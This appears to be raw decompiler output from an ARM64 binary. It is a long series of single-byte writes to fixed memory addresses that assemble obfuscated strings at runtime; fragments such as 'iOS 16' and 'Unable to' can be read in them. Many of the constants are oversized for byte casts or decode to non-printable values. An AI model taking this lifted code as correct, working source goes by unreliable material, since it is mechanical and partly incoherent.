    *(uint8_t *)(0x101fa25d0 + 0x2f) = (0x20 & ~ 0x3c) | 0x1c ^ 0x70;  /* 0x1013dafd8 */
    *(uint8_t *)(0x101fa25d0 + 0x30) = (0xf4 | ~ 0x6e) & 0x6f;  /* 0x1013daff8 */
    *(uint8_t *)(0x101fa25d0 + 0x31) = 0xb9;  /* 0x1013db010 */
    *(uint8_t *)(0x101fa25d0 + 0x32) = 0x61;  /* 0x1013db01c */
    *(uint8_t *)(0x101fa25d0 + 0x33) = (0xf5 & ~ 0x96) | 0x2;  /* 0x1013db034 */
    *(uint8_t *)(0x101fa25d0 + 0x34) = 0x12;  /* 0x1013db050 */
    *(uint8_t *)(0x101fa25d0 + 0x35) = 0x69;  /* 0x1013db060 */
    *(uint8_t *)(0x101fa25d0 + 0x36) = 0x7e;  /* 0x1013db074 */
    *(uint8_t *)(0x101fa25d0 + 0x37) = 0xffffff65;  /* 0x1013db080 */
    *(uint8_t *)(0x101fa25d0 + 0x38) = (0xdc & ~ 0x9a) | 0x2 ^ 0x66666666;  /* 0x1013db09c */
    *(uint8_t *)(0x101fa25d0 + 0x39) = 0x74;  /* 0x1013db0ac */
    *(uint8_t *)(0x101fa25d0 + 0x3a) = (0x3c & ~ 0x54) | 0x40;  /* 0x1013db0c4 */
    *(uint8_t *)(0x101fa25d0 + 0x3b) = 0x72;  /* 0x1013db0d0 */
    *(uint8_t *)(0x101fa25d0 + 0x3c) = 0x8 | (0xf2 & ~ 0x68);  /* 0x1013db0ec */
    *(uint8_t *)(0x101fa25d0 + 0x3d) = 0x61;  /* 0x1013db0fc */
    *(uint8_t *)(0x101fa25d0 + 0x3e) = 0x67;  /* 0x1013db110 */
    *(uint8_t *)(0x101fa25d0 + 0x3f) = 0x20;  /* 0x1013db11c */
    *(uint8_t *)(0x101fa25d0 + 0x40) = (0x42 & ~ 0x23) | 0x21;  /* 0x1013db130 */
    *(uint8_t *)(0x101fa25d0 + 0x41) = (0xc2 & ~ 0xa4) | 0x24;  /* 0x1013db148 */
    *(uint8_t *)(0x101fa25d0 + 0x42) = (0xb8 & ~ 0xcc) | 0x44;  /* 0x1013db15c */
    *(uint8_t *)(0x101fa25d0 + 0x43) = 0x65;  /* 0x1013db16c */
    *(uint8_t *)(0x101fa25d0 + 0x44) = 0x72;  /* 0x1013db17c */
    *(uint8_t *)(0x101fa25d0 + 0x45) = 0x20;  /* 0x1013db188 */
    *(uint8_t *)(0x101fa25d0 + 0x46) = (0x76 & ~ 0x53) | 0x1;  /* 0x1013db1a0 */
    *(uint8_t *)(0x101fa25d0 + 0x47) = 0x44444464;  /* 0x1013db1ac */
    *(uint8_t *)(0x101fa25d0 + 0x48) = 0x60;  /* 0x1013db1c0 */
    *(uint8_t *)(0x101fa25d0 + 0x49) = 0x73;  /* 0x1013db1cc */
    *(uint8_t *)(0x101fa25d0 + 0x4a) = (0x9b & ~ 0xfe) | 0x64;  /* 0x1013db1e8 */
    *(uint8_t *)(0x101fa25d0 + 0x4b) = 0x50;  /* 0x1013db200 */
    *(uint8_t *)(0x101fa25d0 + 0x4c) = 0x7777776f;  /* 0x1013db20c */
    *(uint8_t *)(0x101fa25d0 + 0x4d) = (0x6c & ~ 0x2) | 0x2;  /* 0x1013db224 */
    *(uint8_t *)(0x101fa25d0 + 0x4e) = (0x71 & ~ 0x3a) | 0xa ^ 0x2f;  /* 0x1013db24c */
    *(uint8_t *)(0x101fa25d0 + 0x4f) = (0xb2 & ~ 0xc1) | 0x41;  /* 0x1013db268 */
    *(uint8_t *)(0x101fa25d0 + 0x50) = 0x69;  /* 0x1013db27c */
    *(uint8_t *)(0x101fa2560) = 0x6c;  /* 0x1013db298 */
    *(uint8_t *)(0x101fa2560 + 0x1) = 0x61;  /* 0x1013db2a8 */
    *(uint8_t *)(0x101fa2560 + 0x2) = 0x7d;  /* 0x1013db2c0 */
    *(uint8_t *)(0x101fa2560 + 0x3) = (0x67 & ~ 0x9e) | 0x98 ^ 0x97;  /* 0x1013db2e0 */
    *(uint8_t *)(0x101fa2560 + 0x4) = 0x63;  /* 0x1013db2ec */
    *(uint8_t *)(0x101fa2560 + 0x5) = 0x68;  /* 0x1013db2fc */
    *(uint8_t *)(0x101fa2560 + 0x6) = (0xe5 & ~ 0x81) | 0x0;  /* 0x1013db310 */
    *(uint8_t *)(0x101fa2560 + 0x7) = 0x0;  /* 0x1013db320 */
    *(uint8_t *)(0x101fa2780) = 0x94 | (0x2 & ~ 0x94);  /* 0x1013db34c */
    *(uint8_t *)(0x101fa2780 + 0x1) = 0x30 | (0x8b & ~ 0x3b);  /* 0x1013db36c */
    *(uint8_t *)(0x101fa2780 + 0x2) = (0xe & ~ 0x5d) | 0x51;  /* 0x1013db384 */
    *(uint8_t *)(0x101fa2780 + 0x3) = 0x31;  /* 0x1013db394 */
    *(uint8_t *)(0x101fa2780 + 0x4) = 0x36;  /* 0x1013db3a4 */
    *(uint8_t *)(0x101fa2780 + 0x5) = 0x9b | (0x64 & ~ 0xbb);  /* 0x1013db3bc */
    *(uint8_t *)(0x101fa2780 + 0x6) = 0x53;  /* 0x1013db3d4 */
    *(uint8_t *)(0x101fa2780 + 0x7) = 0x7b;  /* 0x1013db3f0 */
    *(uint8_t *)(0x101fa2780 + 0x8) = 0xffffff72;  /* 0x1013db3fc */
    *(uint8_t *)(0x101fa2780 + 0x9) = 0x69;  /* 0x1013db410 */
    *(uint8_t *)(0x101fa2780 + 0xa) = 0x6e;  /* 0x1013db41c */
    *(uint8_t *)(0x101fa2780 + 0xb) = 0x67;  /* 0x1013db428 */
    *(uint8_t *)(0x101fa2780 + 0xc) = 0x42;  /* 0x1013db438 */
    *(uint8_t *)(0x101fa2780 + 0xd) = 0xbc & (0x53 | ~ 0x3c);  /* 0x1013db454 */
    *(uint8_t *)(0x101fa2780 + 0xe) = 0xfffffffffffffffb;  /* 0x1013db468 */
    *(uint8_t *)(0x101fa2780 + 0xf) = 0x72;  /* 0x1013db478 */
    *(uint8_t *)(0x101fa2780 + 0x10) = (0x70 & ~ 0xa8) | 0x88 ^ 0xbc;  /* 0x1013db494 */
    *(uint8_t *)(0x101fa2780 + 0x11) = 0x20;  /* 0x1013db4a4 */
    *(uint8_t *)(0x101fa2780 + 0x12) = 0xffffff52;  /* 0x1013db4b0 */
    *(uint8_t *)(0x101fa2780 + 0x13) = 0x65;  /* 0x1013db4c0 */
    *(uint8_t *)(0x101fa2780 + 0x14) = 0x6d;  /* 0x1013db4d4 */
    *(uint8_t *)(0x101fa2780 + 0x15) = (0x12 & ~ 0x7d) | 0x6d;  /* 0x1013db4e8 */
    *(uint8_t *)(0x101fa2780 + 0x16) = 0xcccccc74;  /* 0x1013db4f4 */
    *(uint8_t *)(0x101fa2780 + 0x17) = 0xe2;  /* 0x1013db50c */
    *(uint8_t *)(0x101fa2780 + 0x18) = 0xffffffffffffffe3;  /* 0x1013db520 */
    *(uint8_t *)(0x101fa2780 + 0x19) = (0x31 & ~ 0xf2) | 0xc2 ^ 0xa2;  /* 0x1013db544 */
    *(uint8_t *)(0x101fa2780 + 0x1a) = (0x25 & ~ 0x49) | 0x48;  /* 0x1013db560 */
    *(uint8_t *)(0x101fa2780 + 0x1b) = (0x9a & ~ 0x3f) | 0x25 ^ 0xc9;  /* 0x1013db584 */
    *(uint8_t *)(0x101fa2780 + 0x1c) = 0x20;  /* 0x1013db594 */
    *(uint8_t *)(0x101fa2780 + 0x1d) = 0xffffff6e;  /* 0x1013db5a0 */
    *(uint8_t *)(0x101fa2780 + 0x1e) = 0x65;  /* 0x1013db5b0 */
    *(uint8_t *)(0x101fa2780 + 0x1f) = 0x65;  /* 0x1013db5c0 */
    *(uint8_t *)(0x101fa2780 + 0x20) = 0x64;  /* 0x1013db5cc */
    *(uint8_t *)(0x101fa2780 + 0x21) = 0xc | (0xd2 & ~ 0x5e);  /* 0x1013db5ec */
    *(uint8_t *)(0x101fa2780 + 0x22) = 0xaf;  /* 0x1013db604 */
    *(uint8_t *)(0x101fa2780 + 0x23) = (0x38 & ~ 0x59) | 0x41;  /* 0x1013db61c */
    *(uint8_t *)(0x101fa2780 + 0x24) = 0xdf & (0xb6 | ~ 0x96);  /* 0x1013db638 */
    *(uint8_t *)(0x101fa2780 + 0x25) = 0x77;  /* 0x1013db644 */
    *(uint8_t *)(0x101fa2780 + 0x26) = 0x6f;  /* 0x1013db650 */
    *(uint8_t *)(0x101fa2780 + 0x27) = 0x72;  /* 0x1013db65c */
    *(uint8_t *)(0x101fa2780 + 0x28) = 0x6b;  /* 0x1013db668 */
    *(uint8_t *)(0x101fa2780 + 0x29) = (0x27 & ~ 0x65) | 0x40 ^ 0x2b;  /* 0x1013db68c */
    *(uint8_t *)(0x101fa2780 + 0x2a) = 0x90 | (0x4b & ~ 0xda);  /* 0x1013db6ac */
    *(uint8_t *)(0x101fa2780 + 0x2b) = (0x5d & ~ 0x3a) | 0x22;  /* 0x1013db6c4 */
    *(uint8_t *)(0x101fa2780 + 0x2c) = (0x4d & ~ 0xdf) | 0x92 ^ 0xb2;  /* 0x1013db6dc */
    *(uint8_t *)(0x101fa2780 + 0x2d) = 0xffffff65;  /* 0x1013db6e8 */
    *(uint8_t *)(0x101fa2780 + 0x2e) = 0xffffffffffffffff;  /* 0x1013db6fc */
    *(uint8_t *)(0x101fa2780 + 0x2f) = 0xffffff74;  /* 0x1013db708 */
    *(uint8_t *)(0x101fa2780 + 0x30) = 0x72;  /* 0x1013db718 */
    *(uint8_t *)(0x101fa2780 + 0x31) = 0x61;  /* 0x1013db724 */
    *(uint8_t *)(0x101fa2780 + 0x32) = (0x6b & ~ 0x47) | 0x4 ^ 0xc;  /* 0x1013db744 */
    *(uint8_t *)(0x101fa2780 + 0x33) = 0x74;  /* 0x1013db754 */
    *(uint8_t *)(0x101fa2780 + 0x34) = 0x33333368;  /* 0x1013db760 */
    *(uint8_t *)(0x101fa2780 + 0x35) = (0x23 & ~ 0x51) | 0x50;  /* 0x1013db778 */
    /* 0x1013db784: bfxil w10, w9, #0, #3 */
    *(uint8_t *)(0x101fa2780 + 0x36) = 0x9d;  /* 0x1013db788 */
    *(uint8_t *)(0x101fa2780 + 0x37) = 0x75;  /* 0x1013db79c */
    *(uint8_t *)(0x101fa2780 + 0x38) = 0x64;  /* 0x1013db7ac */
    *(uint8_t *)(0x101fa2780 + 0x39) = 0x3b;  /* 0x1013db7c0 */
    *(uint8_t *)(0x101fa2780 + 0x3a) = 0x20;  /* 0x1013db7d0 */
    *(uint8_t *)(0x101fa2780 + 0x3b) = 0x70;  /* 0x1013db7e0 */
    *(uint8_t *)(0x101fa2780 + 0x3c) = 0x74;  /* 0x1013db7ec */
    *(uint8_t *)(0x101fa2780 + 0x3d) = 0x68;  /* 0x1013db7f8 */
    *(uint8_t *)(0x101fa2780 + 0x3e) = 0x77;  /* 0x1013db810 */
    *(uint8_t *)(0x101fa2780 + 0x3f) = (0xca & ~ 0xaf) | 0x25;  /* 0x1013db82c */
    *(uint8_t *)(0x101fa2780 + 0x40) = 0x61;  /* 0x1013db83c */
    *(uint8_t *)(0x101fa2780 + 0x41) = 0x64;  /* 0x1013db84c */
    *(uint8_t *)(0x101fa2780 + 0x42) = (0x31 & ~ 0x6e) | 0x4e;  /* 0x1013db860 */
    *(uint8_t *)(0x101fa2780 + 0x43) = 0x63;  /* 0x1013db870 */
    *(uint8_t *)(0x101fa2780 + 0x44) = 0x72;  /* 0x1013db87c */
    *(uint8_t *)(0x101fa2780 + 0x45) = (0xa & ~ 0x6f) | 0x65;  /* 0x1013db898 */
    *(uint8_t *)(0x101fa2780 + 0x46) = 0x61;  /* 0x1013db8a8 */
    *(uint8_t *)(0x101fa2780 + 0x47) = 0xffffff74;  /* 0x1013db8b4 */
    *(uint8_t *)(0x101fa2780 + 0x48) = 0x65;  /* 0x1013db8c4 */
    *(uint8_t *)(0x101fa2780 + 0x49) = 0xa0 | (0x52 & ~ 0xf2);  /* 0x1013db8e4 */
    *(uint8_t *)(0x101fa2780 + 0x4a) = 0x73;  /* 0x1013db8f8 */
    *(uint8_t *)(0x101fa2780 + 0x4b) = (0xc8 & ~ 0x12) | 0x12 ^ 0xaf;  /* 0x1013db924 */
    *(uint8_t *)(0x101fa2780 + 0x4c) = (0x24 & ~ 0x0) | 0x0 ^ 0x57;  /* 0x1013db948 */
    *(uint8_t *)(0x101fa2780 + 0x4d) = (0x32 & ~ 0x9b) | 0x89 ^ 0xd9;  /* 0x1013db960 */
    *(uint8_t *)(0x101fa2780 + 0x4e) = 0x7d;  /* 0x1013db974 */
    *(uint8_t *)(0x101fa2780 + 0x4f) = 0x7e;  /* 0x1013db988 */
    *(uint8_t *)(0x101fa2780 + 0x50) = 0x64;  /* 0x1013db998 */
    *(uint8_t *)(0x101fa2780 + 0x51) = 0xffffff65;  /* 0x1013db9a4 */
    *(uint8_t *)(0x101fa2780 + 0x52) = 0x66;  /* 0x1013db9c0 */
    *(uint8_t *)(0x101fa2780 + 0x53) = 0x7f;  /* 0x1013db9d4 */
    *(uint8_t *)(0x101fa2780 + 0x54) = 0xd5;  /* 0x1013db9ec */
    *(uint8_t *)(0x101fa2780 + 0x55) = 0x70;  /* 0x1013db9fc */
    /* 0x1013dba08: bfxil w9, w10, #0, #2 */
    *(uint8_t *)(0x101fa2780 + 0x56) = 0x23;  /* 0x1013dba0c */
    *(uint8_t *)(0x101fa2780 + 0x57) = 0x72;  /* 0x1013dba1c */
    *(uint8_t *)(0x101fa2780 + 0x58) = 0x92 | (0x2d & ~ 0xb7);  /* 0x1013dba38 */
    *(uint8_t *)(0x101fa2780 + 0x59) = 0x74;  /* 0x1013dba44 */
    *(uint8_t *)(0x101fa2780 + 0x5a) = 0x22222275;  /* 0x1013dba50 */
    *(uint8_t *)(0x101fa2780 + 0x5b) = 0x76;  /* 0x1013dba68 */
    *(uint8_t *)(0x101fa2780 + 0x5c) = (0x4b & ~ 0x25) | 0x24;  /* 0x1013dba7c */
    *(uint8_t *)(0x101fa2780 + 0x5d) = 0x7f;  /* 0x1013dba94 */
    *(uint8_t *)(0x101fa2780 + 0x5e) = 0x64;  /* 0x1013dbaa4 */
    *(uint8_t *)(0x101fa2780 + 0x5f) = 0xd6 | (0x9 & ~ 0xd6);  /* 0x1013dbac4 */
    *(uint8_t *)(0x101fa2780 + 0x60) = 0x6e;  /* 0x1013dbad0 */
    *(uint8_t *)(0x101fa2780 + 0x61) = 0x6f;  /* 0x1013dbae8 */
    *(uint8_t *)(0x101fa2780 + 0x62) = 0x20;  /* 0x1013dbaf8 */
    *(uint8_t *)(0x101fa2780 + 0x63) = 0xff & (0x5 | ~ 0x75);  /* 0x1013dbb18 */
    *(uint8_t *)(0x101fa2780 + 0x64) = 0x74;  /* 0x1013dbb28 */
    *(uint8_t *)(0x101fa2780 + 0x65) = 0x68;  /* 0x1013dbb38 */
    *(uint8_t *)(0x101fa2780 + 0x66) = 0x76;  /* 0x1013dbb4c */
    *(uint8_t *)(0x101fa2780 + 0x67) = 0x65;  /* 0x1013dbb58 */
    *(uint8_t *)(0x101fa2780 + 0x68) = (0xcd & ~ 0xac) | 0x20;  /* 0x1013dbb6c */
    *(uint8_t *)(0x101fa2780 + 0x69) = 0x9f & (0x72 | ~ 0x16);  /* 0x1013dbb8c */
    *(uint8_t *)(0x101fa2780 + 0x6a) = 0x7a;  /* 0x1013dbbbc */
    *(uint8_t *)(0x101fa254c) = 0x53;  /* 0x1013dbbd0 */
    *(uint8_t *)(0x101fa254c + 0x1) = 0xfffffffffffffff1;  /* 0x1013dbbe4 */
    *(uint8_t *)(0x101fa254c + 0x2) = 0x36;  /* 0x1013dbbf8 */
    *(uint8_t *)(0x101fa254c + 0x3) = 0x6d;  /* 0x1013dbc0c */
    *(uint8_t *)(0x101fa254c + 0x4) = 0xf7 & (0x19 | ~ 0x77);  /* 0x1013dbc2c */
    *(uint8_t *)(0x101fa254c + 0x5) = 0x67;  /* 0x1013dbc3c */
    *(uint8_t *)(0x101fa254c + 0x6) = 0x42;  /* 0x1013dbc48 */
    *(uint8_t *)(0x101fa254c + 0x7) = 0xd0;  /* 0x1013dbc60 */
    *(uint8_t *)(0x101fa254c + 0x8) = 0x61;  /* 0x1013dbc6c */
    *(uint8_t *)(0x101fa254c + 0x9) = 0x72;  /* 0x1013dbc7c */
    *(uint8_t *)(0x101fa254c + 0xa) = 0xdb & (0xb5 | ~ 0xd1);  /* 0x1013dbcb0 */
    *(uint8_t *)(0x101fa254c + 0xb) = 0xff & (0x5 | ~ 0x5);  /* 0x1013dbccc */
    *(uint8_t *)(0x101fa2520) = (0xd4 & ~ 0xbd) | 0x29;  /* 0x1013dbce4 */
    *(uint8_t *)(0x101fa2520 + 0x1) = (0xd9 & ~ 0x3b) | 0x22 ^ 0xad;  /* 0x1013dbcfc */
    *(uint8_t *)(0x101fa2520 + 0x2) = 0x53;  /* 0x1013dbd08 */
    *(uint8_t *)(0x101fa2520 + 0x3) = 0x31;  /* 0x1013dbd14 */
    *(uint8_t *)(0x101fa2520 + 0x4) = 0x55555536;  /* 0x1013dbd20 */
    *(uint8_t *)(0x101fa2520 + 0x5) = 0x20;  /* 0x1013dbd30 */
    *(uint8_t *)(0x101fa2520 + 0x6) = 0x70;  /* 0x1013dbd48 */
    *(uint8_t *)(0x101fa2520 + 0x7) = (0xa8 & ~ 0x26) | 0x6 ^ 0xfc;  /* 0x1013dbd64 */
    *(uint8_t *)(0x101fa2520 + 0x8) = (0x2d & ~ 0xbd) | 0x90;  /* 0x1013dbd80 */
    *(uint8_t *)(0x101fa2520 + 0x9) = 0xec;  /* 0x1013dbd90 */
    *(uint8_t *)(0x101fa2520 + 0xa) = 0x5f;  /* 0x1013dbd9c */
    *(uint8_t *)(0x101fa2520 + 0xb) = (0xa3 & ~ 0x70) | 0x50 ^ 0xa7;  /* 0x1013dbdc0 */
    *(uint8_t *)(0x101fa2520 + 0xc) = 0x61;  /* 0x1013dbdd0 */
    *(uint8_t *)(0x101fa2520 + 0xd) = 0x73;  /* 0x1013dbde0 */
    *(uint8_t *)(0x101fa2520 + 0xe) = 0x6f;  /* 0x1013dbdf8 */
    *(uint8_t *)(0x101fa2520 + 0xf) = 0x20;  /* 0x1013dbe04 */
    *(uint8_t *)(0x101fa2520 + 0x10) = 0x66;  /* 0x1013dbe18 */
    *(uint8_t *)(0x101fa2520 + 0x11) = 0x61;  /* 0x1013dbe28 */
    *(uint8_t *)(0x101fa2520 + 0x12) = 0x69;  /* 0x1013dbe34 */
    *(uint8_t *)(0x101fa2520 + 0x13) = (0xe5 | ~ 0x76) & 0x7e;  /* 0x1013dbe4c */
    *(uint8_t *)(0x101fa2520 + 0x14) = 0x92 | (0x29 & ~ 0xb3);  /* 0x1013dbe6c */
    *(uint8_t *)(0x101fa2520 + 0x15) = 0x64;  /* 0x1013dbe78 */
    *(uint8_t *)(0x101fa2520 + 0x16) = 0x79;  /* 0x1013dbe90 */
    *(uint8_t *)(0x101fa2520 + 0x17) = 0x66;  /* 0x1013dbea0 */
    *(uint8_t *)(0x101fa2520 + 0x18) = 0x71;  /* 0x1013dbebc */
    *(uint8_t *)(0x101fa2520 + 0x19) = 0xcd;  /* 0x1013dbed4 */
    *(uint8_t *)(0x101fa2520 + 0x1a) = 0x20;  /* 0x1013dbee0 */
    *(uint8_t *)(0x101fa2520 + 0x1b) = 0x27;  /* 0x1013dbeec */
    *(uint8_t *)(0x101fa2520 + 0x1c) = 0x7d;  /* 0x1013dbf0c */
    *(uint8_t *)(0x101fa2520 + 0x1d) = 0x73;  /* 0x1013dbf18 */
    *(uint8_t *)(0x101fa2520 + 0x1e) = 0x77;  /* 0x1013dbf2c */
    *(uint8_t *)(0x101fa2520 + 0x1f) = (0x40 & ~ 0x40) | 0x0;  /* 0x1013dbf38 */
    *(uint8_t *)(0x101fa24b0) = 0x69;  /* 0x1013dbf54 */
    *(uint8_t *)(0x101fa24b0 + 0x1) = 0x5555554f;  /* 0x1013dbf60 */
    *(uint8_t *)(0x101fa24b0 + 0x2) = 0x53;  /* 0x1013dbf78 */
    *(uint8_t *)(0x101fa24b0 + 0x3) = (0xb7 & ~ 0x86) | 0x0;  /* 0x1013dbf88 */
    *(uint8_t *)(0x101fa24b0 + 0x4) = 0x36;  /* 0x1013dbf98 */
    *(uint8_t *)(0x101fa24b0 + 0x5) = 0x20;  /* 0x1013dbfb0 */
    *(uint8_t *)(0x101fa24b0 + 0x6) = 0x55;  /* 0x1013dbfbc */
    *(uint8_t *)(0x101fa24b0 + 0x7) = (0x75 & ~ 0x1b) | 0xa;  /* 0x1013dbfd8 */
    *(uint8_t *)(0x101fa24b0 + 0x8) = (0xbc & ~ 0xdd) | 0x41;  /* 0x1013dbfe8 */
    *(uint8_t *)(0x101fa24b0 + 0x9) = 0x62;  /* 0x1013dbff8 */
    *(uint8_t *)(0x101fa24b0 + 0xa) = 0x6c;  /* 0x1013dc008 */
    *(uint8_t *)(0x101fa24b0 + 0xb) = 0x65;  /* 0x1013dc014 */
    /* 0x1013dc024: bfxil w9, w8, #0, #4 */
    *(uint8_t *)(0x101fa24b0 + 0xc) = (0xf0 & ~ 0x4c) ^ 0x9c;  /* 0x1013dc030 */
    *(uint8_t *)(0x101fa24b0 + 0xd) = 0x74;  /* 0x1013dc048 */
    *(uint8_t *)(0x101fa24b0 + 0xe) = 0x6f;  /* 0x1013dc05c */
    *(uint8_t *)(0x101fa24b0 + 0xf) = 0x21;  /* 0x1013dc070 */
    *(uint8_t *)(0x101fa24b0 + 0x10) = 0x56;  /* 0x1013dc084 */
    *(uint8_t *)(0x101fa24b0 + 0x11) = 0x69;  /* 0x1013dc094 */
    *(uint8_t *)(0x101fa24b0 + 0x12) = 0x6e;  /* 0x1013dc0a0 */
    /* 0x1013dc0ac: bfxil w8, w9, #0, #6 */
    *(uint8_t *)(0x101fa24b0 + 0x13) = 0x5b;  /* 0x1013dc0b0 */
    *(uint8_t *)(0x101fa24b0 + 0x14) = 0xffffff20;  /* 0x1013dc0bc */
    *(uint8_t *)(0x101fa24b0 + 0x15) = 0x7f;  /* 0x1013dc0d8 */
    *(uint8_t *)(0x101fa24b0 + 0x16) = 0x8f & (0x79 | ~ 0xb);  /* 0x1013dc0f8 */
    *(uint8_t *)(0x101fa24b0 + 0x17) = 0x6f;  /* 0x1013dc108 */
    *(uint8_t *)(0x101fa24b0 + 0x18) = 0x9e;  /* 0x1013dc120 */
    *(uint8_t *)(0x101fa24b0 + 0x19) = (0x4a | ~ 0xd0) & 0xf5;  /* 0x1013dc13c */
    *(uint8_t *)(0x101fa24b0 + 0x1a) = 0x7b;  /* 0x1013dc150 */
    *(uint8_t *)(0x101fa24b0 + 0x1b) = 0x73;  /* 0x1013dc168 */
    *(uint8_t *)(0x101fa24b0 + 0x1c) = (0x43 | ~ 0x9c) & 0xbc;  /* 0x1013dc174 */
    *(uint8_t *)(0x101fa24b0 + 0x1d) = 0x27;  /* 0x1013dc188 */
    *(uint8_t *)(0x101fa24b0 + 0x1e) = 0x25;  /* 0x1013dc1a0 */
    *(uint8_t *)(0x101fa24b0 + 0x1f) = 0x73;  /* 0x1013dc1bc */
    /* 0x1013dc1cc: bfxil w0, w11, #0, #7 */
    *(uint8_t *)(0x101fa24b0 + 0x20) = (0x80 & ~ 0x97) ^ 0x30;  /* 0x1013dc1d4 */
    *(uint8_t *)(0x101fa24b0 + 0x21) = 0x60;  /* 0x1013dc1e8 */
    *(uint8_t *)(0x101fa24b0 + 0x22) = 0xff & (0x84 | ~ 0xac);  /* 0x1013dc1fc */
    /* 0x1013dc208: bfxil w9, w8, #0, #7 */
    *(uint8_t *)(0x101fa24b0 + 0x23) = (0x80 & ~ 0xab) ^ 0x5b;  /* 0x1013dc214 */
    *(uint8_t *)(0x101fa24b0 + 0x24) = 0x72;  /* 0x1013dc22c */
    *(uint8_t *)(0x101fa24b0 + 0x25) = (0x23 | ~ 0xb3) & 0xff;  /* 0x1013dc248 */
    *(uint8_t *)(0x101fa24b0 + 0x26) = 0x6b;  /* 0x1013dc260 */
    *(uint8_t *)(0x101fa24b0 + 0x27) = 0x65;  /* 0x1013dc26c */
    *(uint8_t *)(0x101fa24b0 + 0x28) = (0x1c & ~ 0x6f) | 0x63;  /* 0x1013dc284 */
    *(uint8_t *)(0x101fa24b0 + 0x29) = 0x73;  /* 0x1013dc290 */
    *(uint8_t *)(0x101fa24b0 + 0x2a) = 0xffffffffffffffff;  /* 0x1013dc2a4 */
    *(uint8_t *)(0x101fa24b0 + 0x2b) = 0xffffff6c;  /* 0x1013dc2b0 */
    *(uint8_t *)(0x101fa24b0 + 0x2c) = 0x69;  /* 0x1013dc2cc */
    *(uint8_t *)(0x101fa24b0 + 0x2d) = (0x2c | ~ 0xa0) & 0xf3;  /* 0x1013dc2dc */
    *(uint8_t *)(0x101fa24b0 + 0x2e) = 0x74;  /* 0x1013dc2ec */
    *(uint8_t *)(0x101fa24b0 + 0x2f) = 0x20;  /* 0x1013dc2f8 */
    *(uint8_t *)(0x101fa24b0 + 0x30) = 0x6b;  /* 0x1013dc310 */
    *(uint8_t *)(0x101fa24b0 + 0x31) = 0x6e;  /* 0x1013dc320 */
    *(uint8_t *)(0x101fa24b0 + 0x32) = 0x8c;  /* 0x1013dc338 */
    *(uint8_t *)(0x101fa24b0 + 0x33) = (0xcd & ~ 0xd8) | 0x10 ^ 0x7d;  /* 0x1013dc358 */
    *(uint8_t *)(0x101fa24b0 + 0x34) = 0x6f;  /* 0x1013dc370 */
    *(uint8_t *)(0x101fa24b0 + 0x35) = (0xad & ~ 0xdf) | 0x52;  /* 0x1013dc394 */
    *(uint8_t *)(0x101fa24b0 + 0x36) = (0xb & ~ 0x24) | 0x24;  /* 0x1013dc3a4 */
    *(uint8_t *)(0x101fa24b0 + 0x37) = 0x90 | (0x6 & ~ 0x96);  /* 0x1013dc3bc */
    *(uint8_t *)(0x101fa24b0 + 0x38) = 0xffffffffffffffe7;  /* 0x1013dc3d0 */
    *(uint8_t *)(0x101fa24b0 + 0x39) = (0x5c & ~ 0x3a) | 0x22;  /* 0x1013dc3e4 */
    *(uint8_t *)(0x101fa24b0 + 0x3a) = 0x73;  /* 0x1013dc3fc */
    *(uint8_t *)(0x101fa24b0 + 0x3b) = 0x65;  /* 0x1013dc414 */
    *(uint8_t *)(0x101fa24b0 + 0x3c) = (0x2b & ~ 0xcb) | 0xc0 ^ 0x94;  /* 0x1013dc428 */
    *(uint8_t *)(0x101fa24b0 + 0x3d) = 0x73;  /* 0x1013dc43c */
    *(uint8_t *)(0x101fa24b0 + 0x3e) = (0x5d | ~ 0x82) & 0xa2;  /* 0x1013dc454 */
    *(uint8_t *)(0x101fa24b0 + 0x3f) = 0x75;  /* 0x1013dc464 */
    *(uint8_t *)(0x101fa24b0 + 0x40) = 0x7e;  /* 0x1013dc47c */
    *(uint8_t *)(0x101fa24b0 + 0x41) = 0x61;  /* 0x1013dc488 */
    *(uint8_t *)(0x101fa24b0 + 0x42) = 0x88;  /* 0x1013dc4a0 */
    *(uint8_t *)(0x101fa24b0 + 0x43) = 0x61;  /* 0x1013dc4b4 */
    *(uint8_t *)(0x101fa24b0 + 0x44) = 0x86 | (0x78 & ~ 0xee);  /* 0x1013dc4c8 */
    *(uint8_t *)(0x101fa24b0 + 0x45) = 0x6e;  /* 0x1013dc4dc */
    *(uint8_t *)(0x101fa24b0 + 0x46) = 0x61;  /* 0x1013dc4ec */
    *(uint8_t *)(0x101fa24b0 + 0x47) = 0x62;  /* 0x1013dc504 */
    *(uint8_t *)(0x101fa24b0 + 0x48) = 0x28;  /* 0x1013dc514 */
    *(uint8_t *)(0x101fa24b0 + 0x49) = 0x65;  /* 0x1013dc520 */
    *(uint8_t *)(0x101fa24b0 + 0x4a) = (0x91 & ~ 0xb8) | 0x28;  /* 0x1013dc53c */
    *(uint8_t *)(0x101fa24b0 + 0x4b) = (0xb5 & ~ 0xb5) | 0x0;  /* 0x1013dc554 */
    *(uint8_t *)(0x101fa2430) = 0x69;  /* 0x1013dc574 */
    *(uint8_t *)(0x101fa2430 + 0x1) = (0xba & ~ 0xf5) | 0x45;  /* 0x1013dc590 */
    *(uint8_t *)(0x101fa2430 + 0x2) = 0x53;  /* 0x1013dc5a4 */
    *(uint8_t *)(0x101fa2430 + 0x3) = (0xa0 & ~ 0xb1) | 0x11 ^ 0x20;  /* 0x1013dc5c4 */
    *(uint8_t *)(0x101fa2430 + 0x4) = 0x36;  /* 0x1013dc5dc */
    *(uint8_t *)(0x101fa2430 + 0x5) = 0x13;  /* 0x1013dc5f0 */
    *(uint8_t *)(0x101fa2430 + 0x6) = 0xfd & (0x2a | ~ 0x78);  /* 0x1013dc610 */
    *(uint8_t *)(0x101fa2430 + 0x7) = (0x4b & ~ 0x53) | 0x10 ^ 0x7d;  /* 0x1013dc630 */
    *(uint8_t *)(0x101fa2430 + 0x8) = (0xb4 & ~ 0x19) | 0x9 ^ 0xc0;  /* 0x1013dc650 */
    *(uint8_t *)(0x101fa2430 + 0x9) = (0x98 | ~ 0x8) & 0x6f;  /* 0x1013dc670 */
    *(uint8_t *)(0x101fa2430 + 0xa) = (0x5f | ~ 0xd4) & 0xf4;  /* 0x1013dc684 */
    *(uint8_t *)(0x101fa2430 + 0xb) = (0xda & ~ 0xfe) | 0x24 ^ 0x41;  /* 0x1013dc69c */
    *(uint8_t *)(0x101fa2430 + 0xc) = 0xffffff43;  /* 0x1013dc6a8 */
    *(uint8_t *)(0x101fa2430 + 0xd) = 0x61;  /* 0x1013dc6c0 */
    *(uint8_t *)(0x101fa2430 + 0xe) = 0x7c;  /* 0x1013dc6d4 */
